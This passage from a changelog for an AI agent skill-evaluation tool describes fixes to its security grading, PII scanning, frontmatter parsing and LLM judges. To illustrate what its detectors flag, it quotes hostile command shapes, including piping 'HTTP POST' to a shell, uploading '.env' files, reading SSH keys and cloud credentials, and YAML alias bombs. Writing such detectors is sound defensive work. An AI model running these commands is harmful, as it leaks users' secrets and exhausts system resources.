  `n`, `r`, or `t`, such as `\runs\` or `\t\`, unless that name holds a
  character other than a letter, a digit, `_`, `.`, `~`, `$`, `%`, or `-`, such
  as `\runs(old)\`, or no backslash follows it, as in `\notes.txt`; the URL then
  ends there. A copied run's path right after a `\n`, `\r`, or `\t` escape or an
  ANSI code, such as a color or erase-line code, is now replaced with the run
  ID, and the escape or code is kept, also with no URL before it. 0.8.0 sent
  such a path as is after a word, as in `done.\n/srv/...`, or after a raw ANSI
  code, and replaced an escape or an escaped code with it otherwise. A relative
  path after such an escape is no longer read as an absolute one. A field over
  65,536 characters with no whitespace after its limit now keeps a masked
  prefix, cut at punctuation such as `,` or `}` but never inside a URL's user
  info or host, so `Error: ` followed by minified JSON no longer arrives as
  `Error: ...<truncated>`.

- Tier 3 HTML **Attempt Details** now show an agent timeout that a later
  scored attempt recovered under `--stop-on-pass`, and count it in the case's
  attempts. In 0.8.0 a case that timed out on attempt 1, passed on attempt 2
  and skipped attempt 3 read `1 of 2 scored` and `passed on scored attempt 2`,
  with nothing about the timeout; it now reads `A1: timed out, recovered`,
  `1 of 3 scored` and `passed on attempt 2`. The Result column says
  `passed on attempt N` for every case, because N is the attempt's number, not
  a count of scored attempts. `tier3 evaluate` also prints one line for each
  agent with recovered timeouts. Scores, pass@k and attempt coverage are
  unchanged.

- Tier 3 security grading again warns about network exfiltration, lowering
  the Security score to 0.5, for an HTTPie method word after a capitalized
  `HTTP`, `HTTPS`, or `Http` word in cases that 0.8.0 stopped flagging: the
  `HTTP` word follows a pass-through wrapper or a `$VAR` command word, as in
  `strace -f HTTP POST URL`, or is printed into a pipe by `echo` or `printf`,
  as in `echo HTTP POST URL | sh`, or a brace-expanded `name:@file` header
  item such as `X-Data:{@,}.env` follows it. Both the host checker and the
  bundled Harbor verifier apply the fix. Prose such as
  `Use HTTP POST to create an item.` in a here-document or an unpiped `echo`
  still does not warn.

- `tier3 compare` reads standard-policy Overall lift from `lift.json` when the
  arms have different metric applicability, matching the canonical report.
  Missing lift data is shown as `-`; custom-only and legacy agents retain their
  arm-difference comparison.

- Tier 2 `similarity-check` and context deduplication now parse Markdown
  frontmatter within fixed structure limits: 100 nesting levels, 20,000 nodes,
  1,024 alias references, 1,024 items in one mapping or sequence, 65,536
  characters in one value, and integers up to 14,000 bits, with aliases and
  merge keys counted after expansion. In 0.8.0 both used plain
  `yaml.safe_load`, and `similarity-check` converted a `name` or `description`
  that was not a string to text. A 477-byte `SKILL.md` whose frontmatter chains
  YAML aliases produced an 82-million-character description, and a 543-byte
  one that chains merge keys took 180 MB in context deduplication; each further
  level multiplies the cost by ten. Mapping frontmatter over a limit now stops
  `similarity-check` with an error that names the manifest, and context
  deduplication with a CRITICAL `manifest_complexity_limit` finding, before any
  provider call. Text between the `---` lines that is not a mapping is still
  not frontmatter and is never checked against these limits.
  `similarity-check` now excludes a manifest whose `name`, `title`, or
  `description` is a non-empty value that is not a string, such as `name: 2048`
  or `name: yes`, with the coverage reason `non_string_name_or_description`
  instead of converting the value. Its debug diagnostic omits the absolute
  manifest path, keeping private host-directory names out of logs.
  An empty, zero, or false value such as `0`,
  `false`, or `[]` still gets `missing_name_or_description`. Either way, like
  any excluded manifest, it makes the scan incomplete. It stops with an error
  that names the manifest when a value is longer than 16,384 characters, the
  per-field catalog text limit; description mode still also caps
  `name: description` at 16,384 characters. An invalid tagged value such as
  `!!int ""`, an impossible date such as `2024-02-30`, or a decimal integer
  longer than 4,300 digits (Python's default limit for converting text to an
  integer) now counts as invalid frontmatter instead of stopping either check
  with an unexpected error. A repeated key still keeps its last value in both
  checks. `tier3 select-decoys` and group-mode decoy loading
  (`skill_workspace.decoy_manifest`) read the target's and each selected
  skill's frontmatter the same way. A `name` or `description` that is not a
  string, such as `name: yes`, now fails them with `Decoy selection requires a
  skill with a root SKILL.md whose frontmatter is a valid YAML mapping with a
  non-empty string name and description` instead of being converted to text;
  invalid YAML, such as an unquoted `description: Use when: debugging logs`, and
  an empty value get the same message. Frontmatter over a limit, or a value
  longer than 16,384 characters, fails them with an error that names the
  manifest.

- The Tier 3 verdict is now FAIL when a scored dimension is below 0.40 and
  another dimension has no score. In 0.8.0 a dimension with no score made the
  agent NEUTRAL before the 0.40 check ran. Correctness has no score when no
  case defines `ground_truth`, so an agent with Efficiency 0.1 got a NEUTRAL
  verdict. For such a run the overall verdict in `BENCHMARK.md` is now FAIL
  (was INCOMPLETE). The JSON report's `tier3.verdict` and `publication_status`
  are `fail` (were `neutral` and `incomplete`), and the Tier 3 result's
  `status` is `failed` (was `passed`). The terminal's Tier 3 line reads failed.
  The `--format markdown` report shows publication status FAIL (was
  INCOMPLETE), a Failed count of 1 (was 0) and verdict FAIL (was NEUTRAL). The
  `tier3-benchmark.md` that `tier3 evaluate` writes reads FAIL (was NEUTRAL).
  The HTML Tier 3 card reads `Failed (advisory)` in a default `validate` run,
  and `Changes required` with `--block-on-agent-eval` and in the
  `tier3 evaluate` report, where it read Neutral. The HTML Tier 3 summary opens
  with `Completed-agent result: FAIL` and says other execution failures need
  attention, as it already did for a run with every dimension scored, in place
  of `Verdict at a glance: Neutral`. A dimension with no score still keeps an
  agent from passing, and exit codes do not change. This FAIL also applies when
  every required check passes. A run with a failed required check, such as one
  with a `destructive_command` finding, already gets FAIL from that check (see
  Changed).

## 0.8.0 - 2026-11-05

### Added

- Private runtime runs retain sanitized loading, coverage, MCP, behavior and
  comparison views before cleanup. The saved snapshot supports offline reports
  in all six existing formats, with explicit missing evidence and omissions.
  Public command activation remains deferred.

- `skillevaluator tier3 feedback RUN_DIR [--skill PATH]` opens a terminal chat
  about one completed Tier 3 run. Answers are grounded in that run's scores,
  with-skill and baseline comparisons, every case's attempts with per-metric
  scores, measured agent tokens and seconds, execution errors, and the report's
  saved feedback, without evaluating again or regenerating LLM feedback. It uses
  the configured `SKILL_EVAL_LLM_PROVIDER` and `SKILL_EVAL_LLM_MODEL`, sends the
  run ID instead of the local path, redacts credential-shaped text, and writes
  nothing to disk. No request is sent before the first question. `LLMClient`
  gains `chat(messages)` for multi-turn requests with the same retries and typed
  errors as `completions()`.

- Opt-in `LLM_JUDGE_FALLBACK_POLICY` and `LLM_JUDGE_RETRY_POLICY` for the Tier 3
  standard judges. `LLM_JUDGE_FALLBACK_POLICY=replace` lets only the judge
  model and the `LLM_JUDGE_FALLBACK_MODELS` entries answer, without the
  built-in `claude-opus-4-8` refusal fallback. `LLM_JUDGE_RETRY_POLICY=strict`
  tries at most three models with two requests each within the judge's time
  budget, moves on only when a model is unavailable, ends the judge on a
  refusal or a quota, budget, safety, or security error, and scores only a
  first reply that is exactly one JSON object. Any other value stops a run
  with standard grading before trials start. The defaults, `append` and
  `legacy`, keep the current behavior.

- Rubric evaluation JSON reports name the provider and model that gave each
  score as `llm_provider` and `llm_model_used` in the skill's `rubric_eval`
  success detail and, for a single skill, also in `rubric_eval`. Tier 3
  conclusions and recommendations written by the LLM, and LLM-written
  dimensions returned by `compute_dimensions`, record the model that wrote
  them as `model`. For a Claude 5.5 or later model on the native Claude API
  this is the model the reply names: the server-side refusal fallback model,
  not the configured model, when the fallback answered. Otherwise it is the
  configured model, unless a server-side `fallback` block in the reply names
  another model.

- The Tier 3 verifier saves every LLM judge attempt to `judge_attempts.json`
  next to the trial's `skill_evaluator_reward.json`, rewritten after each
  attempt so it also explains a judge that failed. Each entry records the
  metric, attempt number, method (`llm`, `ragas` or `salvage`), judge model,
  status, and the problem with a rejected reply, plus the prompt and reply
  with long text shortened. A `behavior_check` score rebuilt from a truncated
  reply adds a `salvage` entry. Configured credentials, common key shapes,
  URL userinfo, `Authorization`, API-key, token and `Cookie` header values,
  and the values of credential flags such as `--token` and
  `curl -u user:password` are masked. Rewards record
  `judge_contract: skill-evaluator-judges-v2`, a reserved name that custom
  graders cannot use.

- `--pii-waivers PATH` on `validate`, `tier1`, and `pii-scan` accepts a
  reviewed PII value without relaxing the whole check through a severity
  override. Each waiver names the PII check, the file (relative to the waiver
  file's directory), the line, the SHA-256 digest that PII findings now report
  as `evidence_sha256`, a reason, an owner, and a `created`/`expires` window
  of at most 366 days, and it stops applying as soon as any of them no longer
  matches. Other values on the same line are still reported. Reports list each
  waiver for a scanned file as applied (INFO), stale (LOW), or expired
  (MEDIUM), so one file can serve single-skill, folder, and catalog runs. A
  malformed file is rejected with exit code 2; through the Python API it
  applies no waivers and fails the PII scan with a HIGH
  `invalid-pii-waiver-file` finding. Credential checks cannot be waived, and
  their findings, like any finding whose value reports mask, carry no digest.
  Waivers are never discovered automatically inside the scanned skill; pass
  the file with `--pii-waivers`.

- Every finding now has stable IDs for tracking across runs and validators.
  `finding_id` (`SEF-…`) is derived from the finding's category, check,
  message, and suggestion, so it survives line moves, whitespace or case
  changes, and severity overrides. Location text a check copies into its
  message is left out of it: the `in <file>:<line>` in a secret detection
  message, also in a folder or plugin run that prefixes the file path, and
  the `— N occurrences (…)` list a PII scan message ends with. A file name in
  a message or suggestion, as script lint and secret detection write, stays
  part of the ID. `occurrence_id` (`SEO-…`) adds the file, line, and line
  content. Otherwise identical findings in different files or skills
  share one `finding_id`, so they count as one unique finding with one
  occurrence per location. When CI redacts a detected credential from a
  report, it recomputes the IDs from the redacted text and renders the HTML,
  Markdown, and SARIF copies from that JSON, so no ID is derived from a
  removed value. The JSON report and the HTML report's embedded data
  add `finding_counts` (raw records, distinct occurrences, unique findings,
  and duplicates removed), `finding_groups` (each unique finding with its
  validators and every location, including each location a PII finding
  lists for a repeated value, also in a folder run), and `message_counts`
  (error and warning strings with no finding behind them, such as failed
  gates and scanner or execution errors, but not the workflow scope note for
  a stage that configuration skips, plus informational messages other than
  the `[OK]` line recorded for each passed check); each JSON result also
  carries its own `finding_counts`. Markdown adds a Finding Reconciliation
  table, most severe first, and per-finding IDs. `total_errors`,
  `total_warnings`, and `severity_counts` are unchanged.

- `--skillspector-baseline FILE` on `validate`, `tier1`, and `security-scan`
  applies an audited SkillSpector suppression baseline, so reviewed false
  positives no longer leave the security check failed or `INCOMPLETE`.
  Baselines apply only when passed explicitly; one shipped inside the skill is
  never used, and suppressed findings without a requested baseline still fail
  closed. A rule without a literal run in its `id` (two characters)
  or in its `path` or `message` (four), such as `id: "*"` or `message: "*e*"`, or a version 2 rule or fingerprint without a `reason`, is
  rejected before the scan, as are entries that are not mappings, unparseable
  files, and files beyond SkillSpector's size and YAML expansion limits; an
  empty file is an empty baseline. A baseline kept inside the skill is
  excluded from the scan, including the staged copy used when the skill has
  `evals/` outputs. JSON reports add `results[].skillspector_baseline` with the
  outcome (`applied`, `no_matches`, `fingerprint_version_mismatch`,
  `llm_stage_unmatched`, or `not_applied`), the baseline file name and
  `sha256:` digest (never its local path), scanner versions, and per-stage
  finding counts with the suppressed findings' severities and rule IDs, and Markdown and HTML reports show the outcome as a
  `skillspector_baseline` line. Fingerprints ignored after a SkillSpector
  upgrade, or not matched by the LLM stage, are reported instead of silently
  suppressing nothing; fingerprints only match static-only runs.

- Tier 3 **Measured Agent Resources** split each trial's trajectory time into
  LLM seconds and tool seconds, plus LLM milliseconds per prompt + completion
  token, with with-skill-minus-baseline deltas in the HTML report and the
  `resources` JSON object. Native ATIF timing is used when present; otherwise
  the time is inferred from step timestamps and the `Wall time` header of Codex
  shell and `apply_patch` output, so the default Codex agent on Harbor 0.24
  gets real values. Each trial records its timing source, and a comparison that
  mixes native and inferred timing carries a `mixed_timing_sources` caveat.
  Trials with unmeasured tool calls (for example `update_plan`, web search or
  MCP tools) stay `N/A`, and the time between multi-step Harbor steps is not
  counted. Deltas keep the existing complete-arm and matching-case rules;
  scores, verdicts and gates do not change.

- `scripts/ci/check_public_benchmarks.py` accepts `--expected-source-repository`,
  `--expected-source-revision` and `--expected-evaluator-container-revision`,
  so a publishing pipeline can check that each card names the source it asked
  to evaluate. A card of any verdict fails when the matching `Evaluated source`,
  `Evaluated source revision` or `Evaluator container revision` line is
  missing, `not recorded`, malformed, duplicated or different. Values are
  compared in the canonical form the card records, and any of these options
  implies `--require-files`. Without them the scan is unchanged.

### Changed

- Name the shared OSS validation policy `default` for both public and private
  repositories. Keep `--profile external`, `--external`, and the legacy
  environment value as compatibility aliases without changing validation rules.
  The CI image now selects `default`; GitHub and GitLab templates explain that
  policy selection does not control report visibility. Existing image pins keep
  their previous label until upgraded to an image containing this change.
  New report policy metadata uses `profile: default` and `audience: all`; its
  digest and bundled source path change with the name. Saved reports are not
  rewritten.

- The Markdown summary and the HTML report's summary now count findings the
  same way: each unique finding once, at its highest severity, however many
  lines, files, skills or validators report it. Markdown's Total Issues adds
  distinct occurrences, raw records, and errors and warnings with no finding
  behind them, such as failed gates and incomplete scans; its severity
  breakdown counts unique findings. In HTML, the tier cards, the Tier 1
  Findings and Blocking critical + high numbers, the verdict sentence, the
  skill finding badges and the gate policy line count unique findings, and
  the Findings number shows the same occurrence, raw-record and no-finding
  counts beneath it when they differ from the unique count. Both formats used
  to add up raw records, so a finding reported on several lines or by two
  validators counted more than once. The HTML report's embedded and exported
  data changes `summary.total_issues` the same way: it now counts unique
  findings plus errors and warnings with no finding behind them, instead of
  raw errors plus warnings; the raw finding count is in
  `summary.raw_finding_occurrences` and `finding_counts.raw_occurrences`. The
  JSON `skills[].issue_count`, contributor totals, `total_errors`,
  `total_warnings` and `severity_counts` still count raw records.

- The Tier 3 per-evaluator drill-down and steps chart now include baseline
  (without-skill) trials. The drill-down adds a Condition column and shows
  metrics that only baseline rows scored; the steps chart plots one series per
  agent and condition from every trial, for up to 200 eval cases. Cases with
  missing or partial step telemetry stay gaps instead of zeros or partial
  averages. The token chart remains with-skill only; Measured Agent Resources
  compares token totals across both arms.

- Tier 3 `accuracy` grades the outcome only. The `SKILL_IDENTIFIED` criterion,
  which capped a correct answer from the no-skill baseline at 0.8 on positive
  cases, is replaced by `FORMAT_FOLLOWED`: the response follows any output
  format the question explicitly requires, and when none is required it is
  true only if the response gives an answer. A trial that ran but gave no
  answer still scores `0.0`, as before. Skill use is still scored by
  `skill_execution`. Every case and both arms use the same five criteria, so
  rewards no longer record `excluded_criteria` or the
  `applicable-accuracy-criteria/v1` policy; reports still read older rewards
  that do. `judge_accuracy` still accepts the `skill_identification_applicable`
  keyword but ignores it. Expect baseline accuracy to rise and accuracy lift to
  fall for the same runs.

- Tier 3 LLM judges return verdicts only, and the verifier computes every
  score: `accuracy` is passing criteria divided by five, `goal_accuracy` is
  `1.0` when the goal was achieved and `0.0` otherwise, and `behavior_check` is
  the share of expected behaviors observed. A `score` field in a reply is
  ignored, and the prompts no longer ask for one. An invalid reply is retried
  once with the exact problem, for example `steps not judged: [2]`, instead of
  a generic format reminder. The prompt examples are valid replies for the task
  at hand, and the goal prompt no longer shows an empty tool-call section.

### Fixed

- Tier 3 behavior-check evidence bundles now count a final answer cut by
  the final-response section limit as truncated. The omission check
  compared two renderings that both capped that section (800 characters
  by default), so a long final answer could lose its middle to the cap
  while the bundle claimed `truncated: false`. The comparison now runs
  against a rendering without the final-response section limit. An answer
  that still reaches the judge in full is not flagged, including one split
  between the compact history and the end of the final-response section.
  The `reason` names each setting that cut evidence:
  `SKILL_EVAL_BEHAVIOR_CHECK_BUDGET`, `SKILL_EVAL_BEHAVIOR_FINAL_RESPONSE_LIMIT`,
  or both. Caps inside individual sections (write bodies, history summaries)
  are unchanged. The evidence-budget documentation now names both causes of
  a `behavior_check` truncation and which setting raises each.

- Tier 3 security grading no longer reports a network-exfiltration warning,
  which lowered the Security score to 0.5, for HTTP method prose such as
  `Use HTTP POST to create an item.` or `Document HTTP PUT semantics.` in a
  here-document or `apply_patch` body. Linux finds a command by its exact name,
  so a later bare `HTTP`, `HTTPS`, or `Http` word does not start HTTPie, and
  its method word is no longer read as an upload. Its body items, piped or
  redirected input, `--raw`, and a method word before a `name:@file` header
  item, even a quoted or escaped one, or before a `$VAR` word still warn, as do
  a lowercase `http PUT URL`, a path or `.exe` word such as `./HTTP POST URL`
  or `HTTP.exe POST URL`, an `HTTP POST URL` command word, and any upload in
  the same action. Both the host checker and the bundled Harbor verifier apply
  the rule.

- Tier 3 Docker and Kata runs retry a Claude Code or Codex install that fails,
  for example on a dropped download or a package mirror error, instead of
  failing the trial on the first attempt. Up to three attempts run within
  Harbor's agent setup timeout, so an install that keeps failing still fails
  the trial. A slow failure that would leave no room for another attempt is
  not retried, so the trial reports the install error rather than a setup
  timeout, and each retry warning ends with the failed command's output.
  Platform probe and transport errors are not retried, and local mode still
  checks the installed CLI once.

- Tier 3 `--stop-on-pass` (or `harbor.stop_on_pass: true`) no longer ignores
  `--n-concurrent`. Every case and attempt previously ran one at a time, so
  large evaluations took several times longer than the configured concurrency
  allowed. Up to `n_concurrent` cases now run at once per agent. A case's
  attempts still run one after another and stop after its first pass, the
  with-skill and without-skill arms still run one after the other, and the
  merged arm results keep dataset order.

- Tier 2 context deduplication no longer stops skills with many repeated
  sections at the `llm_cluster_member_limit` work limit. A candidate cluster
  with more than 64 members was reported as incomplete even when its review
  prompt fit the 64,000-character budget. The member limit now equals the
  512-chunk ceiling, which the chunk check already enforces, so it is only a
  guard and never stops a scan on its own; the per-cluster prompt, total
  prompt, and cluster-count limits decide. When a cluster's request (system
  prompt plus cluster text) would exceed 64,000 characters, each exactly
  repeated text is sent once as `SHARED CONTENT n` when that makes the request
  shorter; a short text repeated under long headings stays inline. A Markdown
  section is compared without its own heading line, so the same body under
  different headings is shared too. Every occurrence keeps its own entry with
  its file, section, line range, and heading line. Distinct text is never
  dropped or sampled, so a cluster still over the budget stays incomplete with
  `llm_prompt_size_limit`. Duplicate and `llm_refused` finding messages name
  at most 64 member locations and source files and count the rest; the JSON
  `source_files` list stays complete.

- On the native Claude API, the Tier 3 judges' `judge_model_used` names the
  server-side fallback model when the API serves a repeated request straight
  from that model. Such a reply has no `fallback` content block, so the label
  now comes from the reply's own `model` field instead of the configured
  model. `judge_fallback_used` is then `true`, and Skill Lift treats such a
  case like an in-call fallback: when another condition, attempt or step of
  the case was judged by the configured model, the case leaves that judge
  metric's lift and is counted in `judge_mixed_cases`.

- Tier 2 `similarity-check` and `context-optimization-check` no longer abort
  with a "symlink or reparse point" error when a skill or collection aliases
  one agent directory to another, such as `.agents -> .claude`. A directory
  link whose name is not a scanned file type and whose relative target is a
  regular directory found by the same scan is skipped without being followed,
  so the target directory is scanned once. Absolute links and Windows
  junctions, broken or escaping links, links to the scan root or one of the
  alias's parent directories, `..` after a named component, and aliases that
  point at another link remain rejected.

- PII scans no longer report Luhn-valid timestamps and digests as CRITICAL
  credit cards that fail `validate` and `pii-scan`. A number is skipped when a
  label such as `timestamp_microseconds:`, `event_timestamp:`, `unix_time`,
  `epoch_us`, `sha256:`, or `checksum=` directly precedes it, or when it sits
  inside a longer ASCII identifier or hex token such as `id_1707938736269577`;
  a card after a payment word and an underscore (`card_4532015112830366`,
  `cc_...`), in Markdown underscore emphasis (`_4532015112830366_`), after a string
  escape such as `\n` or a percent-encoded byte such as `%3D`, or written
  directly next to Chinese, Japanese, or Korean text is still reported. Known
  test card numbers, now including other widely published test cards such as
  `4242424242424242` and `5555555555554444`, are excepted however their digits
  are grouped (`4111 1111 1111 1111`). They no longer hide a different card
  number on the same line, so a card listed next to a test card is now
  reported. The exponent of a scientific-notation value such as
  `1.000000e+00` is no longer reported as an international phone number.
  GPS-shaped decimal pairs now need a geospatial cue (GPS, latitude/longitude,
  lat/lng, `latlong`/`lonlat` keys, WGS 84, a `geo:` URI, a Google, Apple,
  OpenStreetMap, or Bing map link, a GeoJSON geometry, `Feature`, or collection
  type or `"geometry"` member, or location, office, address, or degrees, also
  in plural, numeric-suffix, snake_case, or camelCase forms such as
  `locations:`, `lat1`, or `homeLocation`) on the line, on one of the two lines
  before it, or in the file name, so waypoints, poses, quaternions, and
  calibration vectors are no longer reported as location data. Every position
  inside a GeoJSON geometry's `coordinates` array written as JSON, a Python
  dict, or a JS object is still reported. Pairs without a cue, such as
  `coordinates: 37.7749, -122.4194` or `Meet me at 37.7749, -122.4194`, are no
  longer reported either.

- A Tier 3 `claude-code` trial that the model provider's safety classifier
  stops now ends as Harbor's typed `AgentSafetyRefusalError` on the selected
  model, on the Anthropic API, Bedrock, Vertex AI and gateway routes alike.
  Claude Code 2.1.292 retried such a turn on another model from its own table
  (for example `claude-opus-4-8` after Claude Opus 5.5) under the bare
  Anthropic ID: a route that does not serve that ID, such as a gateway, failed
  with HTTP 403 and an `UnknownApiError`, and where the retry succeeded the
  trial was scored as the selected model although another model finished it.
  Generated and native tasks now set `CLAUDE_CODE_DISABLE_REFUSAL_FALLBACK=1`
  in the task environment for every env mode, and neither `harbor.runtime_env`
  nor a native task's `[environment.env]` can turn the fallback back on. Other
  agents ignore the variable. The variable was checked with Claude Code
  2.1.292, the release Harbor installs; local mode keeps the fallback off only
  if the host's Claude Code honors it. A refused attempt is not scored, like
  any other failed trial, so the arm no longer has complete attempt coverage:
  after one refusal in 20 cases with 3 attempts each, it reports
  `Scored attempt coverage is 59/60` and its execution fails.
  `tier3 evaluate` then exits 1, and so does `validate --block-on-agent-eval`.
  On a route that serves the fallback model, such as the Anthropic API, the
  retry used to finish such an attempt and the arm succeeded, so a run that
  completed before can now fail. Rerun it, or evaluate the refused case with
  another model.

- Tier 3 staging no longer fails with `chmod: cannot use dir_fd and
  follow_symlinks together` when it replaces or merges into an existing
  directory or file on Linux hosts whose glibc cannot change a mode without
  following symlinks (glibc before 2.32, or newer glibc without `/proc`). This
  affected, for example, `init-custom-grader` and `init-harbor-task` over an
  existing `evals/` directory. Staging still changes modes without following
  links where the platform supports it. Elsewhere it opens the entry without
  following links, confirms it is the entry it checked, and changes the mode
  through that open descriptor, so a link swapped in is refused instead of
  followed. Only an entry that cannot be opened, such as one its owner cannot
  read, is still changed by name, with an identity check afterwards.

- Local-mode sandbox errors now include Bubblewrap's own failure line when its
  startup probe fails, note that `pivot_root: Operation not permitted` can mean
  an enclosing container's seccomp profile blocks Bubblewrap, and suggest
  `SKILLEVALUATOR_LOCAL_SANDBOX=prefer` alongside `off`.

- The license check now parses SPDX license expressions instead of splitting
  them on operators. Expressions with unbalanced parentheses, such as
  `(MIT OR Apache-2.0`, were allowed, and dangling or repeated operators were
  only sent to review; both now fail with a HIGH
  `unsupported_license_expression` finding. A malformed value without an
  upper-case `AND`, `OR` or `WITH`, such as `mit or (apache-2.0`, is reviewed
  as an unknown license name instead of being allowed, and `(MIT)` is allowed
  as MIT. A blocked license still fails a value that does not parse, such as
  `GPL-3.0 (or later)` or `(GPL-3.0 OR MIT`. The `+`, `-only` and `-or-later`
  forms of blocked licenses, such as `GPL-3.0+`, `AGPL-3.0+` and
  `LGPL-2.1-only`, and deprecated ids such as
  `GPL-2.0-with-classpath-exception` are blocked instead of passing as unknown
  licenses. `Apache-2.0 WITH LLVM-exception` is allowed through a
  new `allowed_license_exceptions` list, while an unlisted exception such as
  `Commons-Clause` still needs review. An allowed frontmatter expression that
  leaves out the allowed license found in a LICENSE file is now a conflict, as
  a single identifier already was. SPDX headers inside Markdown inline code or
  table cells no longer keep the closing backtick or `|`, and a trailing `;` is
  dropped. Names such as `MIT License` are matched as before.

- The quality check no longer reports command-line placeholders in a string
  `argument-hint`, such as `<file> [--strict]` or `<issue_id | symptom>`, as a
  HIGH "XML tags in frontmatter" finding that failed the skill even with
  `--min-score 0`. An unquoted hint such as `[<file>]`, which YAML reads as a
  list of strings, is masked the same way. Role and control tags (`<system>`,
  `<tool_call>`, `<script>`, nested forms, and role words with a `prompt`,
  `message`, `call`, `use`, `result` or `instruction` suffix such as
  `<system_prompt>`), closing tags, attributes, and self-closing tags in
  `argument-hint` are still reported, and every other frontmatter field keeps
  the strict check. A group longer than four words, or one with shell command
  syntax (`;`, `&`, a backtick, `$(`, `${`, or a pipeline such as
  `<curl x | sh>`), is not treated as a placeholder and is still reported. A
  hint with a redirect, that is a `>` that closes no group (`<cmd > file>`,
  `<cmd>file>`, `<cmd 2>file>`, `<curl x> /tmp/y>`), or a group with text
  after a nested placeholder (`<<curl x>/tmp/<y>>`, `<<x><y>>`) or anything
  other than a plain name before it (`<curl;sh<x>>`, `<$(curl x|sh)<x>>`), is
  not masked at all and is still reported. An arrow or comparison between
  groups (`<old> -> <new>`, `<n> >= 1`, `<count> (>0)`) is not a redirect.

- PII scans no longer report card-shaped digits inside a canonical GUID/UUID,
  such as a COM interface ID or the nil UUID, or an all-zero number as a
  CRITICAL credit card. A GUID-shaped value directly after a payment label
  (`card_number:`, `credit_card=`, `cc_no:`, `pan`) on its line or at the end
  of the previous line is still reported. Every card-shaped number on a line is
  now checked, so a GUID or non-Luhn number earlier on the line no longer hides
  a real card number after it.

- Tier 3 security grading no longer gives a critical finding and a security
  score of 0.0 when an agent uses `apply_patch` to write a workspace file that
  only resembles a protected path. The `.aws/credentials` and `.config/gcloud`
  entries now match a patch target with a directory prefix only in a home
  directory (`~/`, `/root/`, `/home/<user>/`, `/Users/<user>/`,
  `C:\Users\<user>\`, `%USERPROFILE%`), after the existing workdir, `cd`, `~`
  and `$HOME` resolution. That resolution now reads a bare `cd` as the home
  directory, skips `cd`/`pushd` options, leaves the directory unchanged for
  `pushd -n`/`popd -n`, reads `/proc/self/root`, `/proc/<pid>/root` and similar
  aliases as `/`, and reads `/proc/self/cwd` as the call's working directory
  and `/proc/<pid>/cwd` as an unknown one. A relative header that itself starts
  with one of these names (`.aws/credentials`, `./.config/gcloud/adc.json`) is
  still flagged whatever directory it resolves against. When the shell decides
  the directory at run time (`cd "$DIR"`, `cd ${HOME:-/root}`, `cd -`, `popd`,
  a variable `workdir`, an operand with quotes or backslashes the shell
  removes, a `cd` inside a subshell, pipeline, branch, quoted `-c` script or
  `||`/`&&` list that may not run, or a `CDPATH` assignment), these entries
  keep the existing match anywhere in the path, and a relative header such as
  `.bashrc` is also checked as a home path. A project file or test fixture such
  as `project/.aws/credentials` is no longer a `sensitive_file_write`; a
  Windows home path such as `C:\Users\<user>\.bashrc` and a `/proc/<pid>/root`
  or `/proc/<pid>/cwd` alias of a protected path now are. A shell `apply_patch`
  now scores like the tool call: the command-text path checks
  skip the file header lines of an argv patch and of a heredoc body fed to
  `apply_patch` (as a `cmd` string or in the `["bash", "-lc", script]` argv
  form), so headers such as `docs/.config/gcloud-setup.md` no longer raise
  `sensitive_path_access`. Header paths that hold shell syntax (`;`, `&`, `|`,
  `<`, `>`, `(`, `)`, `$`, a backtick or `~`) or a word that is itself a
  protected path (`x /root/.ssh/id_rsa`) are always checked, and so is every
  header when the command, or any other word of an argv command, pipes,
  redirects or captures `apply_patch`'s output, including through a `coproc`,
  since that output names each added file.
  Header-shaped lines elsewhere in the command, a heredoc body that a shell
  expands or runs (an unquoted body holding `$`, a backtick or a backslash),
  and heredocs whose extent is uncertain (mixed delimiter quoting, a missing
  terminator, a comment or ANSI-C quote before the operator, or another use of
  the `apply_patch` name) are still checked, as is a `bash -lc "..."` string
  inside a `cmd`. Read and Write tool paths and other shell commands keep the
  existing credential-path matching.

- An `--llm` security scan whose LLM provider keeps failing after
  SkillSpector's bounded retries no longer reports only
  `skillspector-llm failed with unexpected exit code 2: scanner diagnostics were redacted`
  (or `skillspector reported execution_successful=false`). When every failure
  in the SkillSpector v2.12.0+ report is an `llm_connection_retries_exhausted`
  row on an LLM analyzer, the error says that the provider kept failing, that
  this is a retriable provider failure rather than a security finding, and
  that the full scan should be retried when the provider is available. Mixed,
  truncated, malformed or older reports keep the generic error. The scan stays
  `INCOMPLETE` with a nonzero exit, and static findings still decide a
  `FAILED` result.

- Tier 2 deduplication no longer fails a content cluster when the model wraps
  its JSON verdict in prose, puts a fenced block after a short preamble, or
  writes the fenced block on one line. Such replies come from prompt-only JSON,
  which Bedrock always uses and other providers fall back to after rejecting
  the structured-output schema; they previously failed with
  `LLM returned invalid JSON` (or an `IndexError` for the one-line fence) and
  left Tier 2 incomplete. Exactly one embedded JSON object is accepted. Replies
  with several objects are still rejected instead of guessed, and an object
  inside an array or a malformed container is never used as the verdict. As in
  the Tier 3 judge, an object with a repeated key, a `NaN` or `Infinity` value,
  a number that overflows a float or more than 128 levels of nesting is
  rejected, whether it is the whole reply or embedded in prose.

- Tier 3 HTML reports now explain failing evaluator scores. A failing
  evaluator card opens its per-trial evidence, shows the grader's reason
  (or, when the grader recorded none, its message, findings, or failed
  criteria), and quotes a short excerpt of the offending command or artifact.
  A failing cell in the per-evaluator drill-down shows the reason as a
  tooltip. When attempts of one case disagree, the card shows the
  lowest-scoring attempt's reason, so a passing attempt no longer hides a
  failure. Grader reasons and excerpts are credential-redacted, including
  the values of configured credential environment variables. Criteria the
  grader excluded from the score are not listed as failed. Drill-down
  reasons and excerpts are capped at 240 and 300 characters, and
  secret-detector findings never quote their detection pattern back.
  Large reports drop these reasons before any other detail, so they never
  displace the HTML overview or recorded evidence.

- The Tier 3 HTML size notice no longer prints `<built-in method items ...>`
  in place of the number of items the preview omitted.

- Ctrl+C during `tier3 evaluate` now stops the run. The interrupt reached only
  the coordinating thread, so running Harbor jobs kept going in their own
  process groups, agents waiting for a `--max-agents` slot still started, and
  the command appeared to hang until every job finished. Queued agents,
  conditions, and `--stop-on-pass` attempts now never start. Each running
  Harbor job receives SIGTERM and up to 30 seconds to stop its trial
  environments, such as Docker containers, before its process group is
  killed; a second Ctrl+C skips that wait, and on Windows the task tree is
  stopped immediately. Progress shows the agents that are stopping and reports
  the run as interrupted instead of failed unexpectedly.

- The prompt-based `goal_accuracy` judge, which runs whenever the RAGAS scorer
  does not (including with the default NVIDIA Build provider), used the reply's
  `score` field over its `achieved` verdict, so `achieved: false` with
  `score: 1.0` scored 1.0. Other judge replies were also accepted when they
  should have been retried: an `accuracy` reply with only a numeric total
